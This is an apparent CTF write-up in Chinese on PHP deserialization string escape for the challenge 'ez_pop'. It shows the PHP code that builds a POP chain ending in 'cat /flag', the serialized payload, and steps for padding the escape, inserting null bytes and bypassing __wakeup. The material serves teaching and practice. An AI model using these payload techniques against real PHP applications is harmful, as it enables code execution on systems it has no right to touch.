---
title: ez_pop —— PHP 反序列化字符串逃逸与 POP 链构造
categories:
  - CTF
  - Geek2026
tags:
  - PHP反序列化
  - POP链
  - 字符串逃逸
  - str_replace
description: >-
  一道字符串逃逸题：str_replace 把 admin 换成 hacker 导致序列化长度写死与实际不符，配合 POP 链挤出有效载荷，绕过 wakeup
  拿 flag。
abbrlink: c586192c
date: 2026-12-15 22:11:00
updated: 2026-12-15 23:22:00
---

## 题目概述

入口看到 `str_replace` 把 `admin` 替换为 `hacker`，第一反应就是**字符串增加型逃逸**。

| 项目 | 内容 |
| --- | --- |
| 考点 | PHP 反序列化、POP 链、字符串增加逃逸、`__wakeup` 绕过 |
| 逃逸长度 | 229 字符 |
| Flag | 通过 F 类的 `flag_trigger` 执行 `cat /flag` |

<!-- more -->

## 第一步：识别逃逸类型

代码逻辑：

1. 接收两个参数，作为变量传进 class A
2. 序列化后做字符替换
3. 再反序列化

`admin`(5字符) → `hacker`(6字符)，每替换一次**增加 1 字符**。序列化串里声明的长度是写死的，替换后实际变长，多出来的部分就可以被我们控制——这就是字符串增加逃逸。

## 第二步：构造 POP 链

根据提示，链利用是从上往下进行的，这减少了思考量。构造代码：

```php
<?php
$f = new F();
$f -> flag_trigger = 'cat /flag';

$e = new E();
$e -> sink = $f;
#$e -> none = 'none';
$e -> cmd = 'cat /flag';

$d = new D();
$d -> next = $e;
$d -> property = 'dont know';
#$d -> none();

$c = new C();
$c -> target = $d;
$c -> method = 'noneed';

$b = new B();
$b -> action = $c;
// 把 b 当作字符触发 toString

$a = new A('admin', $b);

echo serialize($a);
```

序列化输出：

```
O:1:"A":2:{s:4:"user";s:5:"admin";s:4:"sign";O:1:"B":1:{s:6:"action";O:1:"C":2:{s:6:"target";O:1:"D":2:{s:4:"next";O:1:"E":2:{s:4:"sink";O:1:"F":1:{s:15:"Fflag_trigger";N;}s:3:"cmd";s:9:"cat /flag";}s:8:"property";s:9:"dont know";}s:6:"method";s:6:"noneed";}}}
```

## 第三步：计算逃逸长度

这是本题最容易卡住的地方。

目标：让上面这串序列化结果**在服务端反序列化时真正生效**。但如果在 `sign` 里直接填这串，它会被当成纯文本（因为声明长度写死了）。

做法：在前面补足 `admin`，让**声明长度小于实际替换后的长度**，把后面那串有效载荷"挤"出来。

- 一共需要逃逸 **229 个字符**
- 所以前面写 229 个 `admin`
- 还要把私有属性所属类 F 两边的 **null 字节补齐**：先拿空格占位，URL 编码后找到空格手动改成 `%00`
- 把 B 对象中的属性个数声明改为 2，绕过 `__wakeup`
- 反序列化成功后，后面再赋值的 `sign` 会被当作冗余属性忽略

![字符串逃逸 payload 构造](01-string-escape-payload.png)

## 第四步：成功

![POP 链执行成功拿到 flag](02-pop-chain-success.png)

## 复盘

1. **看到 `str_replace` 改长度就要想到字符串逃逸**，先判断是增加还是减少
2. **POP 链从入口类往下顺推**，别从 sink 往上硬想
3. **私有属性的 null 字节是序列化题的经典坑**，用 `%00` 补
4. **属性个数写错可以绕过 `__wakeup`**，这是反序列化绕过的通用手法
5. 逃逸长度算不准时，先本地 `serialize()` 打印出来，对着数
